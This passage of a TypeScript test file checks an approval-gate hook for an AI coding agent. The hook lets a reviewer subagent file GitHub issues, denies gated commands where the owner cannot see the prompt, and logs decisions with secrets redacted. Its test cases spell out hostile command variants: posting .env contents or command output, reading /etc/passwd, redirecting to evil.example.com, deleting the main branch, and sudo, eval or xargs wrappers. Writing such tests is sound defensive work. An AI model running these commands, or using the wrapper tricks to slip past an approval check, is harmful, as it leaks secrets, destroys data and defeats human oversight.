    'gh api -X POST repos/matabar/matabar/issues -f title=x --jq .html_url',
  ],
  ['G', 'gh api -X POST repos/matabar/matabar/issues -f title=x -q .number'],
  ['G', 'gh api -X POST repos/matabar/matabar/issues -f title'],
  ['G', 'gh api -X POST repos/matabar/matabar/issues -f title=x --paginate'],
  ['G', 'gh api -X POST repos/matabar/matabar/issues -f title=x --preview x'],
  ['G', 'gh api -X POST repos/matabar/matabar/issues -f title=x --cache 1h'],
  // Computed values, globs, comments and ANSI-C quoting.
  [
    'G',
    'gh api -X POST repos/matabar/matabar/issues -f title=x -f body="$(cat .env)"',
  ],
  ['G', 'gh api -X POST repos/matabar/matabar/issues -f title=x -f body=$BODY'],
  ['G', 'gh api -X POST repos/matabar/matabar/issues -f title=x -f body=`id`'],
  [
    'G',
    "gh api -X POST repos/matabar/matabar/issues -f title=x -f body=$'a\\x27b'",
  ],
  ['G', 'gh api -X POST repos/matabar/matabar/issues -f title=x*'],
  ['G', 'gh api -X POST repos/matabar/matabar/issues -f title=x # note'],
  ['G', 'gh api -X POST repos/matabar/matabar/issues -f title=~'],
  // Chains, pipes, redirects and a second line.
  [
    'G',
    'gh api -X POST repos/matabar/matabar/issues -f title=x && gh api -X DELETE repos/matabar/matabar/git/refs/heads/main',
  ],
  [
    'G',
    'gh api -X POST repos/matabar/matabar/issues -f title=x; terragrunt apply',
  ],
  [
    'G',
    'gh api -X POST repos/matabar/matabar/issues -f title=x\nterragrunt apply',
  ],
  ['G', 'gh api -X POST repos/matabar/matabar/issues -f title=x &'],
  ['G', 'echo x | gh api -X POST repos/matabar/matabar/issues -F body=@-'],
  ['G', 'gh api -X POST repos/matabar/matabar/issues -f title=x < /etc/passwd'],
  ['G', 'gh api -X POST repos/matabar/matabar/issues -f title=x > out.json'],
  ['G', '(gh api -X POST repos/matabar/matabar/issues -f title=x)'],
  // Environment, wrappers, other binaries and xargs.
  [
    'G',
    'GH_HOST=evil.example.com gh api -X POST repos/matabar/matabar/issues -f title=x',
  ],
  [
    'G',
    'env GH_HOST=evil.example.com gh api -X POST repos/matabar/matabar/issues -f title=x',
  ],
  ['G', 'sudo gh api -X POST repos/matabar/matabar/issues -f title=x'],
  ['G', 'timeout 5 gh api -X POST repos/matabar/matabar/issues -f title=x'],
  ['G', 'command gh api -X POST repos/matabar/matabar/issues -f title=x'],
  ['G', '/tmp/gh api -X POST repos/matabar/matabar/issues -f title=x'],
  ['G', './gh api -X POST repos/matabar/matabar/issues -f title=x'],
  ['G', "bash -c 'gh api -X POST repos/matabar/matabar/issues -f title=x'"],
  ['G', "eval 'gh api -X POST repos/matabar/matabar/issues -f title=x'"],
  [
    'G',
    'nix develop -c gh api -X POST repos/matabar/matabar/issues -f title=x',
  ],
  ['G', 'bun x gh api -X POST repos/matabar/matabar/issues -f title=x'],
  [
    'G',
    'echo body=@.env | xargs gh api -X POST repos/matabar/matabar/issues -f title=x -F',
  ],
  [
    'G',
    "echo '-X DELETE' | xargs -I{} gh api -X POST repos/matabar/matabar/issues -f title=x {}",
  ],
  ['G', 'gh -R evil/repo api -X POST repos/matabar/matabar/issues -f title=x'],
];

describe('approval gate', () => {
  for (const [expected, command] of cases) {
    test(`${expected} ${JSON.stringify(command)}`, () => {
      expect(decide(command)).toBe(expected === 'G' ? 'ask' : 'none');
    });
  }
  // The issue-filing cases run as the reviewer subagent, the one agent the
  // allow is for.
  for (const [expected, command] of issueCases) {
    test(`reviewer ${expected} ${JSON.stringify(command)}`, () => {
      expect(decide(command, 'default', 'reviewer')).toBe(
        expected === 'G' ? 'ask' : 'allow',
      );
    });
  }
  test('asks for the issue filing outside the reviewer subagent', () => {
    const issue =
      "gh api -X POST repos/matabar/matabar/issues -f title=x -f body='y'";
    expect(decide(issue)).toBe('ask');
    expect(decide(issue, 'bypassPermissions')).toBe('deny');
    for (const agent of [
      '',
      'general-purpose',
      'verifier',
      'Reviewer',
      'reviewer ',
      'plugin:reviewer',
    ])
      expect(decide(issue, 'default', agent)).toBe('ask');
  });
  test('refuses where no prompt is shown', () => {
    expect(
      decide('bun --bun nx run infra:bootstrap-apply', 'bypassPermissions'),
    ).toBe('deny');
    expect(decide('bun --bun nx run infra:bootstrap-apply', 'dontAsk')).toBe(
      'deny',
    );
    expect(decide('bun --bun nx run infra:bootstrap-apply', 'auto')).toBe(
      'ask',
    );
  });
  // #524: on 2026-12-19 a Remote Control session's prompt (entry point
  // claude-desktop, CLAUDE_CODE_BRIDGE_CHILD_HELD_TO_AUTO=1, auto mode) was
  // answered off the Mac while the owner saw none.
  test('refuses where the prompt may not reach the owner', () => {
    const gated = 'terragrunt --working-dir /nonexistent apply';
    const remoteControl = {
      CLAUDE_CODE_ENTRYPOINT: 'claude-desktop',
      CLAUDE_CODE_BRIDGE_CHILD_HELD_TO_AUTO: '1',
      CLAUDE_CODE_CHILD_SESSION: '1',
    };
    for (const mode of ['default', 'acceptEdits', 'plan', 'auto'])
      expect(decideIn(remoteControl, gated, mode)).toBe('deny');
    for (const env of [
      {CLAUDE_CODE_ENTRYPOINT: 'claude-desktop'},
      {CLAUDE_CODE_ENTRYPOINT: 'cli', CLAUDE_CODE_BRIDGE_SESSION: '1'},
      {CLAUDE_CODE_ENTRYPOINT: ''},
      {CLAUDE_CODE_ENTRYPOINT: 'sdk-ts'},
      {CLAUDE_CODE_ENTRYPOINT: 'CLI'},
    ])
      expect(decideIn(env, gated, 'auto')).toBe('deny');
    // No entry point at all.
    const none = run(ROOT, gated, 'default', null, {
      CLAUDE_CODE_ENTRYPOINT: undefined,
    });
    expect(
      JSON.parse(none.stdout.toString()).hookSpecificOutput.permissionDecision,
    ).toBe('deny');
    const reason = JSON.parse(
      run(ROOT, gated, 'auto', null, remoteControl).stdout.toString(),
    ).hookSpecificOutput.permissionDecisionReason;
    expect(reason).toContain('Remote Control');
    expect(reason).toContain('in a terminal');
    // In a mode without prompts the reason gives the terminal route too, not
    // a mode switch that would be refused again.
    const bypass = JSON.parse(
      run(
        ROOT,
        gated,
        'bypassPermissions',
        null,
        remoteControl,
      ).stdout.toString(),
    ).hookSpecificOutput;
    expect(bypass.permissionDecision).toBe('deny');
    expect(bypass.permissionDecisionReason).toContain('in a terminal');
    expect(bypass.permissionDecisionReason).not.toContain('switch the session');
    expect(
      JSON.parse(run(ROOT, gated, 'dontAsk').stdout.toString())
        .hookSpecificOutput.permissionDecisionReason,
    ).toContain('switch the session');
    // Where the prompt shows on the owner's screen, it still asks.
    for (const entry of ['cli', 'claude-vscode'])
      expect(decideIn({CLAUDE_CODE_ENTRYPOINT: entry}, gated, 'auto')).toBe(
        'ask',
      );
    // A cloud session is left as it was.
    expect(
      decideIn(
        {CLAUDE_CODE_ENTRYPOINT: 'remote_projects', CLAUDE_CODE_REMOTE: 'true'},
        gated,
      ),
    ).toBe('ask');
    // Commands it does not gate, and the reviewer's issue filing, are not
    // affected.
    expect(decideIn(remoteControl, 'git status')).toBe('none');
    expect(
      decideIn(
        remoteControl,
        "gh api -X POST repos/matabar/matabar/issues -f title=x -f body='y'",
        'auto',
        'reviewer',
      ),
    ).toBe('allow');
  });
  test('allows the issue filing in every mode', () => {
    const issue =
      "gh api -X POST repos/matabar/matabar/issues -f title=x -f body='y'";
    for (const mode of [
      'default',
      'acceptEdits',
      'auto',
      'bypassPermissions',
      'dontAsk',
    ])
      expect(decide(issue, mode, 'reviewer')).toBe('allow');
  });
  test('blocks on unreadable input', () => {
    const p = Bun.spawnSync(['bun', HOOK], {stdin: Buffer.from('not json')});
    expect(p.exitCode).toBe(2);
  });
});

// The decision log (docs/infrastructure/approval-gate.md, "Decision log").
function logLines(root: string): Array<Record<string, any>> {
  const path = join(root, LOG_PATH);
  if (!existsSync(path)) return [];
  return readFileSync(path, 'utf8')
    .trimEnd()
    .split('\n')
    .map(l => JSON.parse(l));
}

describe('decision log', () => {
  test('writes one line per answer with the input, mode and session start', () => {
    const root = fakeCheckout();
    const p = run(root, 'terragrunt apply', 'auto', null, {
      CLAUDE_CODE_ENTRYPOINT: 'remote-control',
      CLAUDE_CODE_REMOTE: 'true',
      CLAUDE_CODE_BRIDGE_CHILD_HELD_TO_AUTO: '1',
      GH_TOKEN: 'not-logged',
    });
    expect(
      JSON.parse(p.stdout.toString()).hookSpecificOutput.permissionDecision,
    ).toBe('deny');
    const lines = logLines(root);
    expect(lines.length).toBe(1);
    const [l] = lines;
    expect(l.decision).toBe('deny');
    expect(l.reason).toBe('gated');
    expect(Number.isNaN(Date.parse(l.time))).toBe(false);
    expect(l.command).toBeUndefined();
    expect(l.command_sha256).toBe(
      new Bun.CryptoHasher('sha256').update('terragrunt apply').digest('hex'),
    );
    expect(l.command_length).toBe('terragrunt apply'.length);
    expect(l.input).toEqual({
      session_id: 's1',
      transcript_path: join(root, 't.jsonl'),
      cwd: root,
      hook_event_name: 'PreToolUse',
      tool_name: 'Bash',
      tool_use_id: 'toolu_1',
      permission_mode: 'auto',
    });
    expect(l.env.CLAUDE_CODE_ENTRYPOINT).toBe('remote-control');
    expect(l.env.CLAUDE_CODE_REMOTE).toBe('true');
    expect(l.env.CLAUDE_CODE_BRIDGE_CHILD_HELD_TO_AUTO).toBe('1');
    expect(l.env.CLAUDE_PROJECT_DIR).toBe(root);
    expect(l.env.GH_TOKEN).toBeUndefined();
    expect(JSON.stringify(l)).not.toContain('not-logged');
    expect(statSync(join(root, LOG_PATH)).mode & 0o077).toBe(0);
  });
  test('logs deny, the reviewer allow and the agent type', () => {
    const root = fakeCheckout();
    run(root, 'tofu destroy', 'dontAsk');
    run(
      root,
      "gh api -X POST repos/matabar/matabar/issues -f title=x -f body='y'",
      'bypassPermissions',
      'reviewer',
    );
    const lines = logLines(root);
    expect(lines.map(l => l.decision)).toEqual(['deny', 'allow']);
    expect(lines[0].input.permission_mode).toBe('dontAsk');
    expect(lines.map(l => l.reason)).toEqual(['gated', 'reviewer-issue']);
    expect(lines[1].input.agent_type).toBe('reviewer');
    expect(lines[1].input.agent_id).toBe('a1');
  });
  test('keeps no clear secret anywhere in the line', () => {
    const root = fakeCheckout();
    const token = `ghp_${'c'.repeat(36)}`;
    const commands = [
      "tofu apply -var 'db_password=hunter2 correct horse'",
      `gh api -X POST -H 'Authorization: token ${token}' repos/matabar/matabar/actions/runs/1/rerun`,
      "gh secret set DB_PASSWORD --body 'hunter2 x'",
      'gh secret set DB_PASSWORD -b hunter2',
      "printf 'hunter2' | gcloud secrets versions add db-password --data-file=-",
      'gcloud storage cp a https://me:hunter2@example.com/b',
      "gh secret set DB_PASSWORD -b 'ab`hunter2 cd'",
      'git push --force https://me:hunter2@github.com/o/r main',
    ];
    for (const c of commands) run(root, c);
    const lines = logLines(root);
    expect(lines.length).toBe(commands.length);
    for (const l of lines) {
      expect(l.decision).toBe('ask');
      expect(l.reason).toBe('gated');
      expect(JSON.stringify(l)).not.toMatch(/hunter2|horse/);
      expect(JSON.stringify(l)).not.toContain(token);
    }
  });
  test('writes nothing for a command it does not gate', () => {
    const root = fakeCheckout();
    expect(run(root, 'git status').stdout.toString()).toBe('');
    expect(existsSync(join(root, LOG_PATH))).toBe(false);
  });
  test('a log that cannot be written leaves the decision unchanged', () => {
    const root = fakeCheckout();
    // `.claude/logs` is a file, so the log directory cannot be made.
    mkdirSync(join(root, '.claude'));
    writeFileSync(join(root, '.claude', 'logs'), '');
    for (const [mode, want] of [
      ['default', 'ask'],
      ['dontAsk', 'deny'],
    ]) {
      const p = run(root, 'terragrunt apply', mode);
      expect(p.exitCode).toBe(0);
      expect(
        JSON.parse(p.stdout.toString()).hookSpecificOutput.permissionDecision,
      ).toBe(want);
      expect(p.stderr.toString()).toContain('could not write its decision log');
    }
    const plain = run(root, 'git status');
    expect(plain.exitCode).toBe(0);
    expect(plain.stdout.toString()).toBe('');
  });
  test('logs a block on unreadable input', () => {
    const root = fakeCheckout();
    const p = Bun.spawnSync(['bun', HOOK], {
      stdin: Buffer.from('not json'),
      cwd: root,
      env: {...process.env, CLAUDE_PROJECT_DIR: root},
    });
    expect(p.exitCode).toBe(2);
    const [l] = logLines(root);
    expect(l.decision).toBe('block');
    expect(l.reason).toBe('unreadable-input');
    expect(l.input).toBeNull();
  });
});
